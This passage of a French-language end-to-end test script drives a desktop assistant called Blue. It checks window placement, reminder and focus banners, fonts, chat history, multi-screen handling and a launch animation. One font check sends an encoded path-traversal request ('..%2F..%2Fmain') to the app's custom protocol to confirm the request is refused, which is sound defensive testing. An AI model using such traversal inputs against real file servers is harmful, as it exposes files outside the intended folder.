      const f1 = await bornesF(), modeF1 = lireF(), pageF1 = await page.evaluate(() => ({ f: typeof window.blue.flottant === 'function' ? window.blue.flottant() : null, l: innerWidth, h: innerHeight }));
      await page.mouse.click(300, 300); await attendre(700);
      await page.evaluate(() => { const i = window.blue.ile; [i.w, i.h, i.r, i.bx, i.by, i.bs].forEach(s => s.set(s.target)); }); await attendre(200);
      const ouvF = await page.evaluate(() => { const r = document.getElementById('blueIle').getBoundingClientRect(), i = window.blue.ile; return { mode: i.mode, vue: i.view, ile: [Math.round(r.left), Math.round(r.top), Math.round(r.width), Math.round(r.height)], blue: [Math.round(r.left + i.bx.value), Math.round(r.top + i.by.value)] }; });
      await page.keyboard.press('Escape'); await attendre(400);
      await page.evaluate(async () => { if (typeof window.blue.flotter === 'function') await window.blue.flotter(false); }); await attendre(500);
      const f2 = await bornesF(), modeF2 = lireF();
      const egal = (b, c) => Math.abs(b.x - c.x) <= 1 && Math.abs(b.y - c.y) <= 1 && Math.abs(b.width - c.width) <= 1 && Math.abs(b.height - c.height) <= 1;
      chk(poseF === true && egal(f1.b, f1.wa) && modeF1 === 'bulle' && pageF1.f && pageF1.f.x === 300 && pageF1.f.y === 300 && Math.abs(pageF1.l - f1.wa.width) <= 1
        && ouvF.mode === 'expanded' && ouvF.vue === 'prompt' && ouvF.ile.slice(0, 3).join() === '344,268,600' && ouvF.ile[3] >= 150 && ouvF.ile[3] <= 390 && Math.abs(ouvF.blue[0] - 300) <= 2 && Math.abs(ouvF.blue[1] - 300) <= 2
        && egal(f0.b, f0.wa) && egal(f2.b, f0.b) && egal(f1.b, f0.b) && modeF2 === 'haut',
        'posé sur le bureau, sa fenêtre couvre l\'écran de travail et le mode se garde ; un clic sur sa petite île ronde ouvre la discussion à côté d\'elle (depuis le 01/12/2026 ; à la hauteur de son contenu), Blue reste dans sa petite île ; remis en haut, la fenêtre garde la taille de l\'écran de travail (elle ne change plus de taille d\'un mode à l\'autre)',
        { f0: f0.b, poseF, f1, modeF1, pageF1, ouvF, f2: f2.b, modeF2 });
    }
    console.log('═══ L\'ÎLE D\'APRÈS LA DYNAMIC ISLAND, SUR LE BUREAU (29/11/2026)');
    {
      /* le propriétaire, après les dix idées illustrées : « je valide tout ». Sur le bureau, ce qui dure se voit dans la
         bande : le prochain rappel, cinq minutes avant (un résumé neutre : son texte ne vient qu'à l'aperçu), la
         concentration (elle y reste pendant que Blue se fait discret, pas pendant le pilotage) ; le liseré suit le thème du
         système ; l'encoche d'un Mac se règle dans blue.json (la fenêtre monte alors de sa hauteur) */
      const bande = () => page.evaluate(() => { const i = document.getElementById('blueIle'), d = i.querySelector('.blue-direct'); return { mode: window.blue.ile.mode, vue: window.blue.ile.view, direct: d && !d.hidden ? d.textContent : '', tout: i.querySelector('.blue-compact').textContent, discret: window.blue.discret(), sombre: i.classList.contains('sombre') }; });
      const directs = async () => { await page.evaluate(async () => { if (window.blueBureau && window.blueBureau.directs) await window.blueBureau.directs(); }); await attendre(400); };
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(600);
      /* un rappel dans trois minutes */
      const idR = await page.evaluate(async () => (await window.bureau.rappels.programmer({ quand: Date.now() + 3 * 60000, texte: 'Appeler le notaire pour la succession' })).id);
      await directs();
      const r1 = await bande();
      await page.evaluate(() => document.querySelector('#blueIle [data-r="compactO"]').focus()); await page.keyboard.press('ArrowDown'); await attendre(600);
      const r2 = await page.evaluate(() => ({ vue: window.blue.ile.view, titre: (document.querySelector('#blueIle [data-r="apT"]') || {}).textContent || '', detail: (document.querySelector('#blueIle [data-r="apD"]') || {}).textContent || '' }));
      await page.keyboard.press('Escape'); await attendre(300);
      await page.evaluate(id => window.bureau.rappels.annuler(id), idR); await directs(); await attendre(1900);
      const r3 = await bande();
      chk(r1.mode === 'compact' && /^Rappel · [0-3]:\d\d$/.test(r1.direct) && !/notaire|succession/i.test(r1.tout) && r2.vue === 'apercu' && /^Rappel · /.test(r2.titre) && r2.detail === 'Appeler le notaire pour la succession' && r3.direct === '' && r3.mode !== 'expanded',
        'un rappel à moins de cinq minutes se voit dans la bande, en résumé neutre (« Rappel · 2:59 ») ; son texte ne vient qu\'à l\'aperçu ; annulé, la bande se retire', { r1, r2, r3 });
      /* la concentration : dans la bande pendant qu'il se fait discret ; pas pendant le pilotage (discret total) */
      await page.evaluate(() => window.blue.ouvrir()); await attendre(400);
      await dire('Concentre-moi 25 minutes'); await attendre(2400); await directs();
      const c1 = await bande();
      await page.evaluate(() => window.blue.discret(true, true)); await attendre(300);
      const c2 = await bande();
      await page.evaluate(() => window.blue.discret(true, false)); await attendre(300);
      const c3 = await bande();
      await page.evaluate(() => window.blue.ouvrir()); await attendre(400);
      await dire('Arrête la concentration'); await directs();
      const c4 = await bande();
      chk(c1.discret === true && c1.mode === 'compact' && /^Concentration · 2[45]:\d\d$/.test(c1.direct) && c2.mode === 'hidden' && c3.mode === 'compact' && /^Concentration/.test(c3.direct) && c4.discret === false && c4.direct === '',
        'la concentration se lit dans la bande (le temps qui reste) pendant que Blue se fait discret ; pendant le pilotage, elle la quitte ; arrêtée, la bande n\'a plus rien', { c1, c2, c3, c4 });
      /* le liseré suit le thème du système (la fenêtre est transparente : son fond est le bureau) */
      await page.emulateMedia({ colorScheme: 'dark' }).catch(() => {}); await attendre(400);
      const l1 = await bande();
      await page.emulateMedia({ colorScheme: 'light' }).catch(() => {}); await attendre(400);
      const l2 = await bande();
      await page.emulateMedia({ colorScheme: null }).catch(() => {});
      /* l'encoche d'un Mac : réglée dans blue.json, la fenêtre du haut monte de sa hauteur, et la page la reçoit */
      const fichier = path.join(donnees, 'blue.json'), avantE = fs.readFileSync(fichier, 'utf8');
      const hautF = async () => { await page.evaluate(async () => { await window.blue.flotter({ x: 300, y: 300 }); await window.blue.flotter(false); }); await attendre(500); return app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())).getBounds().height); };
      fs.writeFileSync(fichier, JSON.stringify(Object.assign(JSON.parse(avantE), { encoche: { largeur: 180, hauteur: 30 } })));
      const hE = await hautF(), cfgE = await page.evaluate(async () => (await window.bureau.config()).encoche || null);
      fs.writeFileSync(fichier, avantE);
      const hS = await hautF(), cfgS = await page.evaluate(async () => (await window.bureau.config()).encoche || null);
      /* (02/12/2026) la fenêtre couvre l'écran de travail en haut comme posée ; l'encoche l'agrandit de sa hauteur */
      const waH = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().workArea.height);
      chk(l1.sombre === true && l2.sombre === false && hE === waH + 30 && cfgE && cfgE.largeur === 180 && cfgE.hauteur === 30 && hS === waH && cfgS === null,
        'l\'île reconnaît le thème sombre du système (sans liseré autour d\'elle depuis le 02/12/2026) ; l\'encoche d\'un Mac se règle dans blue.json : la fenêtre monte de sa hauteur et la page reçoit ses mesures ; sans réglage, rien', { l1: l1.sombre, l2: l2.sombre, hE, cfgE, hS, cfgS });
    }
    console.log('═══ SA POLICE, SUR LE BUREAU (29/11/2026)');
    {
      /* le propriétaire : « Geist partout ». Sur le bureau, la police vient de blue://bureau (assets/polices), comme ses images ;
         la liste des fichiers servis reste fermée (un autre nom n'est pas servi) */
      const nErrs = errs.length;
      const pol = await page.evaluate(async () => {
        const f = [...document.fonts].filter(x => /Geist/.test(x.family));
        await Promise.race([Promise.all(f.filter(x => x.style === 'normal').map(x => x.load().catch(() => null))), new Promise(r => setTimeout(r, 4000))]);
        const charge = u => typeof FontFace === 'function' ? Promise.race([new FontFace('Essai' + Math.random().toString(36).slice(2), 'url("' + u + '")').load().then(() => true, () => false), new Promise(r => setTimeout(() => r(null), 4000))]) : null;
        return { faces: f.length, chargees: f.filter(x => x.status === 'loaded').length, ile: getComputedStyle(document.getElementById('blueIle')).fontFamily, reponse: getComputedStyle(document.querySelector('#blueIle .blue-rep .blue-txt') || document.body).fontFamily,
          bon: await charge('blue://bureau/assets/polices/geist-latin-wght-italic.woff2'), autre: await charge('blue://bureau/assets/polices/autre.woff2'), hors: await charge('blue://bureau/assets/polices/geist-..%2F..%2Fmain.woff2') };
      });
      chk(pol.faces === 4 && pol.chargees >= 2 && /^"?Geist/.test(pol.ile) && /^"?Geist/.test(pol.reponse) && pol.bon === true && pol.autre === false && pol.hors === false,
        'sur le bureau, sa police (Geist) vient de blue://bureau, comme ses images ; un autre fichier de ce dossier n\'est pas servi', pol);
      /* les deux fichiers demandés exprès et refusés (404) ne sont pas des erreurs de script */
      await attendre(400);
      for (let k = errs.length - 1; k >= nErrs; k--) if (/404/.test(String(errs[k]))) errs.splice(k, 1);
    }
    console.log('═══ LA SUITE DU CHAT, SUR LE BUREAU (30/11/2026)');
    {
      /* le propriétaire, après les idées 11 à 18 illustrées : « apply all fixing ». Sur le bureau, les discussions se gardent
         d'un jour à l'autre (trente jours, dans les données de la page, sur le poste ; rien ne part) : Blue redémarré, la
         précédente est dans « Discussions », sous « Aujourd'hui », et se cherche ; le brouillon revient dans le champ */
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(400);
      await dire('il est quelle heure ?');
      await page.fill('#blueQ', 'Prépare la réunion du lundi'); await attendre(600);
      /* un redémarrage : la session de la page s'efface (sans coucou), la page se recharge */
      await page.evaluate(() => { sessionStorage.clear(); sessionStorage.setItem('blue.bureau.coucou', '1'); });
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]);
      await page.waitForFunction(() => window.blue && window.blue.ile && document.getElementById('blueIle'), null, { timeout: 15000 }); await attendre(900);
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
      const champ = await page.evaluate(() => document.getElementById('blueQ').value);
      await page.click('#blueIle [data-r="discussions"]'); await attendre(600);
      const li = await page.evaluate(() => { const q = s => [...document.querySelectorAll('#blueIle ' + s)]; return { tete: (document.querySelector('#blueIle .blue-hist-tete span') || {}).textContent, groupes: q('.blue-hist-groupe').map(x => x.textContent), titres: q('.blue-hist-item strong').map(x => x.textContent) }; });
      await page.fill('#blueIle [data-r="histChercher"]', 'quelle heure', { timeout: 2000 }).catch(() => {}); await attendre(300);
      const ch = await page.evaluate(() => ({ titres: [...document.querySelectorAll('#blueIle .blue-hist-item strong')].map(x => x.textContent), mark: [...document.querySelectorAll('#blueIle .blue-hist-extrait mark')].map(x => x.textContent) }));
      await page.fill('#blueIle [data-r="histChercher"]', '', { timeout: 2000 }).catch(() => {});
      await page.evaluate(() => window.blue.ile.expand('prompt')); await attendre(300);
      await page.fill('#blueQ', ''); await attendre(500);
      chk(champ === 'Prépare la réunion du lundi' && li.tete === 'Sur cet ordinateur' && li.groupes[0] === 'Aujourd\'hui' && li.titres[0] === 'il est quelle heure ?' && ch.titres[0] === 'il est quelle heure ?' && ch.mark[0] === 'quelle heure',
        'sur le bureau, Blue redémarré : la discussion d\'avant est dans « Discussions » (sur cet ordinateur, sous « Aujourd\'hui »), elle se cherche, et le brouillon revient dans le champ', { champ, li, ch });
    }
    console.log('═══ L\'ÉCRAN OÙ IL VIT, LE PLEIN ÉCRAN, LA FENÊTRE DESSOUS, QUOI DE NEUF (02/12/2026)');
    {
      /* le propriétaire, le 02/12/2026 : « fais les idées 24 à 32 ». Sur le bureau : choisir l'écran où il vit (25 : le
         principal, celui de la souris, un écran nommé, la fenêtre ne bougeant que l'île fermée) ; devant un plein écran il se
         cache (24) ; sous la barre d'une application il ne sort pas de lui-même (31), la fenêtre au premier plan lue par le
         processus d'aide (sa place seulement) ; « Quoi de neuf » a ses lignes pour cette version (28) */
      let E = null; try { E = require(path.join(__dirname, '..', 'bureau', 'ecrans.cjs')); } catch (e) { }
      if (!E) chk(false, 'le module des écrans (bureau/ecrans.cjs) se charge');
      else {
        const D = [{ id: 7, label: 'DELL U2723QE', bounds: { x: 1280, y: 0, width: 1920, height: 1080 } }, { id: 3, label: '', bounds: { x: 0, y: 0, width: 1280, height: 800 } }, { id: 9, label: 'Projecteur', bounds: { x: -1024, y: 100, width: 1024, height: 768 } }];
        const l = E.ecransDe(D, 3), nom = e => e ? e.nom + (e.absent ? '!' : '') : null;
        const ordre = l.map(e => e.rang + ':' + e.nom + (e.principal ? '*' : '')).join('|');
        const choix = [E.choisirEcran(l, undefined), E.choisirEcran(l, 'principal'), E.choisirEcran(l, 'curseur', { x: 1500, y: 300 }), E.choisirEcran(l, 'curseur', { x: 3300, y: 300 }), E.choisirEcran(l, 'curseur', null), E.choisirEcran(l, 'dell'), E.choisirEcran(l, 'Projecteur'), E.choisirEcran(l, '3'), E.choisirEcran(l, 'écran 2'), E.choisirEcran(l, 'Samsung'), E.choisirEcran(l, '8')].map(nom).join('|');
        const z = E.zoneBande({ x: 280, y: 0, width: 720, height: 490 });
        const v = [E.veilleDe({ x: 0, y: 0, w: 1280, h: 800, plein: true }, z, {}), E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, {}), E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, { sousFenetre: false }), E.veilleDe({ x: 0, y: 0, w: 1280, h: 800, plein: true }, z, { pleinEcran: false }), E.veilleDe({ x: 0, y: 0, w: 1280, h: 760 }, z, {}, true), E.veilleDe({ x: 0, y: 300, w: 600, h: 300 }, z, {}), E.veilleDe({ x: 0, y: 0, w: 200, h: 760 }, z, {}), E.veilleDe({ soi: true }, z, {}), E.veilleDe(null, z, {})].map(x => (x.plein ? 'P' : '-') + (x.couvert ? 'C' : '-')).join(' ');
        chk(ordre === '1:Projecteur|2:Écran 2*|3:DELL U2723QE' && choix === 'Écran 2|Écran 2|DELL U2723QE|DELL U2723QE|Écran 2|DELL U2723QE|Projecteur|DELL U2723QE|Écran 2|Écran 2!|Écran 2!'
          && z.x === 500 && z.width === 280 && z.height === 40 && v === 'P- -C -- -C -- -- -- -- --' && E.reglageEcran('') === 'principal' && E.reglageEcran('la souris') === 'curseur' && E.reglageEcran('DELL') === 'DELL',
          'l\'écran où il vit (l\'idée 25), seul dans Node : les écrans rangés de gauche à droite et nommés ; le principal sans réglage, celui de la souris (le plus proche hors de tout écran), un écran nommé par une partie de son nom ou son rang ; un écran absent laisse le principal et le dit ; la fenêtre au premier plan cache Blue en plein écran, ou le couvre quand elle passe sous la bande (un plein écran aussi, quand il ne s\'y cache plus), sauf réglage contraire ou posé ailleurs', { ordre, choix, z, v });
      }
      /* « Quoi de neuf » : cette version a ses lignes (une version sans lignes ne dirait rien), sans tiret long */
      const ver = await app.evaluate(({ app }) => app.getVersion());
      const nv = await page.evaluate(() => window.blueBureau && window.blueBureau.nouveautes ? window.blueBureau.nouveautes() : null);
      const lignesV = nv && nv[ver];
      chk(Array.isArray(lignesV) && lignesV.length >= 3 && lignesV.every(x => typeof x === 'string' && x.length <= 160 && !/—/.test(x)),
        '« Quoi de neuf » (l\'idée 28) : la version ' + ver + ' a ses lignes, courtes et sans tiret long, que Blue dit une fois après la mise à jour', { ver, lignesV });
      /* devant un plein écran, sous une fenêtre : la lecture simulée de la fenêtre au premier plan */
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(500);
      const veille = () => page.evaluate(() => window.blueBureau && window.blueBureau.veille ? window.blueBureau.veille() : null);
      const simuler = async (f, ms) => { await app.evaluate((x, f) => { global.blueEtat.veilleEssai = true; global.blueEtat.veilleSimulee = f; }, f); await attendre(ms || 1600); return veille(); };
      const W = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().bounds);
      const vPlein = await simuler({ x: 0, y: 0, w: W.width, h: W.height, plein: true });
      const modePlein = await page.evaluate(() => [window.blue.ile.mode, Math.round(window.blue.ile.h.target)]);
      const vBarre = await simuler({ x: 0, y: 0, w: W.width, h: W.height - 40, plein: false });
      await page.evaluate(async () => { await window.bureau.reglages.changer('sousFenetre', false); }).catch(() => {}); await attendre(2600);
      const vSans = await veille();
      await page.evaluate(async () => { await window.bureau.reglages.changer('sousFenetre', true); }).catch(() => {}); await attendre(2600);
      const vAvec = await veille();
      const vLoin = await simuler({ x: 40, y: 400, w: 500, h: 300, plein: false });
      const vSoi = await simuler({ soi: true });
      const vRien = await simuler(null);
      chk(vPlein && vPlein.plein && !vPlein.couvert && modePlein[0] === 'hidden' && modePlein[1] === 0 && vBarre.couvert && !vBarre.plein && !vSans.couvert && vAvec.couvert && !vLoin.couvert && !vLoin.plein && !vSoi.couvert && !vSoi.plein && !vRien.couvert && !vRien.plein,
        'sur le bureau, la fenêtre au premier plan (lue chaque seconde) : en plein écran Blue se cache (l\'idée 24) ; sa barre sous la bande, il ne sort plus de lui-même (l\'idée 31 ; « sousFenetre » : false l\'en retire) ; plus bas, ou Blue lui-même, rien', { vPlein, modePlein, vBarre, vSans, vAvec, vLoin, vSoi, vRien });
      /* sous Linux, pour de vrai : une fenêtre X11 au bord haut (le focus du clavier, sans gestionnaire de fenêtres), lue par le
         processus d'aide ; puis une fenêtre de la taille de l'écran : un plein écran */
      if (process.platform === 'linux') {
        await app.evaluate(() => { delete global.blueEtat.veilleSimulee; global.blueEtat.veilleEssai = true; });
        const fenetreX = async (geo) => {
          const fx = require('child_process').spawn('python3', ['-c', FAUSSE_FENETRE].concat(geo.map(String), ['essai', 'Essai']), { stdio: ['pipe', 'pipe', 'pipe'] }), recus = []; let t = '';
          fx.stdout.setEncoding('utf8'); fx.stdout.on('data', d => { t += d; let i; while ((i = t.indexOf('\n')) >= 0) { try { recus.push(JSON.parse(t.slice(0, i))); } catch (e) { } t = t.slice(i + 1); } }); fx.on('error', () => {});
          for (let i = 0; i < 100 && !recus.some(x => x.pret); i++) await attendre(50);
          return fx;
        };
        const f1 = await fenetreX([0, 0, W.width, 120]); await attendre(3500);
        const x1 = await veille(), lu1 = await app.evaluate(() => global.blueEtat.veilleLue);
        f1.kill(); await attendre(2500);
        const x2 = await veille();
        const f2 = await fenetreX([0, 0, W.width, W.height]); await attendre(3000);
        const x3 = await veille(), mode3 = await page.evaluate(() => window.blue.ile.mode);
        f2.kill(); await attendre(2500);
        const x4 = await veille();
        chk(x1 && x1.couvert && !x1.plein && lu1 && lu1.y === 0 && lu1.w === W.width && !x2.couvert && x3.plein && mode3 === 'hidden' && !x4.plein && !x4.couvert,
          'sous Linux, pour de vrai : le processus d\'aide lit la fenêtre au premier plan (une fenêtre X11 au bord haut : Blue ne sort plus par-dessus ; de la taille de l\'écran : il se cache), et rien quand elle s\'en va', { x1, lu1, x2, x3, mode3, x4 });
      }
      await app.evaluate(() => { global.blueEtat.veilleEssai = false; delete global.blueEtat.veilleSimulee; }); await attendre(1500);
      /* l'écran où il vit : deux écrans simulés ; « mes écrans » les dit ; « vis sur l'écran 2 » (une carte) y met la fenêtre ;
         « suis ma souris d'un écran à l'autre » : la fenêtre suit le curseur, mais seulement l'île fermée */
      await app.evaluate((x, w) => { global.blueEtat.ecrans = [{ id: 1, label: '', bounds: w, workArea: w, primary: true }, { id: 2, label: 'Moniteur Essai', bounds: { x: w.x + w.width, y: 0, width: 1600, height: 900 }, workArea: { x: w.x + w.width, y: 0, width: 1600, height: 900 } }]; }, W);
      const bornes = () => app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return w.getBounds(); });
      let r = await dire('mes écrans');
      const liste = r;
      r = await dire('vis sur l\'écran 2'); const carteE = r; r = await confirmer(); await attendre(800);
      const b2 = await bornes();
      await app.evaluate((e, x) => { global.blueEtat.curseurSimule = { x: x, y: 300 }; }, W.x + W.width + 100);
      r = await dire('suis ma souris d\'un écran à l\'autre'); r = await confirmer();
      await app.evaluate((e, x) => { global.blueEtat.curseurSimule = { x: x, y: 300 }; }, W.x + 20); await attendre(1200);
      const bOuverte = await bornes();
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(1500);
      const bFermee = await bornes();
      await page.evaluate(async () => { await window.bureau.reglages.changer('ecran', 'principal'); }).catch(() => {});
      await app.evaluate(() => { delete global.blueEtat.ecrans; delete global.blueEtat.curseurSimule; }); await attendre(1500);
      const b0 = await bornes();
      chk(/Écran 1 \(principal\)/.test(liste) && /Moniteur Essai/.test(liste) && liste.indexOf('Écran 1') < liste.indexOf('Moniteur Essai') && /Moniteur Essai/.test(carteE) && b2.x >= W.x + W.width && bOuverte.x >= W.x + W.width && bFermee.x < W.x + W.width && b0.x < W.x + W.width,
        'l\'écran où il vit (l\'idée 25) : « mes écrans » les dit, de gauche à droite ; « vis sur l\'écran 2 », après sa carte, y met Blue ; « suis ma souris d\'un écran à l\'autre » : il suit le curseur, l\'île fermée seulement', { liste: liste.slice(0, 300), carteE: carteE.slice(0, 200), b2, bOuverte, bFermee, b0 });
    }
    console.log('═══ L\'ESSAI DU 02/12/2026 : « OUVE YOUTUBE », L\'ACCUEIL, LA FENÊTRE');
    {
      /* le propriétaire : « ouve youtube dans mon navigateur » n'était pris par rien ; « pas besoin de "Blue · bureau" » */
      const avantS = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const ry = await dire('ouve youtube dans mon navigateur');
      const ouvertY = await app.evaluate((x, n) => global.blueEtat.navigateur.systeme.slice(n), avantS);
      const etiquette = await page.evaluate(() => { const m = document.querySelector('#blueIle [data-r="model"]'); return { texte: document.getElementById('blueIle').textContent.includes('Blue · bureau'), dit: m ? m.textContent.trim() : '', cache: !m || m.classList.contains('vide') || getComputedStyle(m).display === 'none' }; });
      /* sous le champ, le nom de l'IA quand elle est prête (la suite en a une), sinon rien ; jamais « Blue · bureau » */
      chk(/J'ouvre YouTube/.test(ry) && ouvertY.some(u => /youtube\.com/.test(u)) && !etiquette.texte && (etiquette.cache || (etiquette.dit && !/blue|bureau/i.test(etiquette.dit))),
        '« ouve youtube dans mon navigateur » (le verbe à une lettre près, et « dans mon navigateur ») ouvre YouTube ; sous le champ, plus de « Blue · bureau » (le nom de l\'IA seul, quand elle est prête)', { ry: ry.slice(0, 200), ouvertY, etiquette });
      /* « certaines applications se mettent devant Blue » : il se remet devant, toutes les 2 s, sans prendre le focus */
      const d0 = await app.evaluate(() => global.blueEtat.devant || 0); await attendre(4300);
      const devant = await app.evaluate(({ BrowserWindow }, d0) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { plus: (global.blueEtat.devant || 0) - d0, dessus: w.isAlwaysOnTop(), focus: w.isFocused() }; }, d0);
      chk(devant.plus >= 2 && devant.dessus,
        'devant les autres fenêtres « toujours au-dessus » : Blue se remet devant toutes les 2 s, à son niveau le plus haut, sans prendre le focus', devant);
      /* le génie de macOS (le propriétaire : « implémente l'animation de macOS quand une fenêtre s'ouvre comme un voile
         lorsque l'utilisateur clique sur le raccourci du bureau », « uniquement là où ce sera pertinent ») : un raccourci
         cliqué pendant que Blue tourne (une seconde instance) l'ouvre depuis le point cliqué, où est le curseur */
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); }); await attendre(700);
      const wa = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().workArea);
      const icone = { x: wa.x + 80, y: wa.y + wa.height - 60 };
      await app.evaluate((e, p) => { global.blueEtat.curseurSimule = p; global.blueEtat.genies = []; }, icone);
      await app.evaluate(({ app }) => app.emit('second-instance', {}, [], process.cwd()));
      const vu = await page.waitForFunction(() => { const c = document.querySelector('.blue-genie'); return c ? { bandes: c.querySelectorAll('.blue-genie-b').length } : null; }, null, { polling: 10, timeout: 4000 }).then(h => h.jsonValue()).catch(() => null);
      await page.waitForFunction(() => !document.querySelector('.blue-genie') && window.blue.ile.mode === 'expanded', null, { polling: 50, timeout: 6000 }).catch(() => {});
      const apres = await page.evaluate(() => ({ mode: window.blue.ile.mode, couche: !!document.querySelector('.blue-genie'), opacite: getComputedStyle(document.getElementById('blueIle')).opacity }));
      const envoye = await app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { genies: global.blueEtat.genies, b: w.getBounds() }; });
      await app.evaluate(() => { global.blueEtat.curseurSimule = null; });
      const d = (envoye.genies || [])[0];
      chk(vu && vu.bandes >= 14 && apres.mode === 'expanded' && !apres.couche && apres.opacite === '1' && d && d.x === icone.x - envoye.b.x && d.y === icone.y - envoye.b.y,
        'le raccourci du bureau cliqué pendant que Blue tourne l\'ouvre avec le génie de macOS : il sort du point cliqué (le curseur, ramené dans la page) comme un voile, puis se pose', { vu, apres, envoye: envoye.genies, icone });
      await page.evaluate(() => window.blue.fermer()); await attendre(600);
    }
    console.log('erreurs :', errs);
    chk(!errs.length, 'aucune erreur de script', errs);
  } finally { await app.close(); faux.close(); fauxClaude.close(); fauxMicrosoft.close(); fs.rmSync(tmp, { recursive: true, force: true }); }
  console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
  process.exit(ko ? 1 : 0);
})().catch(e => { console.error('FATAL', e.message); process.exit(1); });
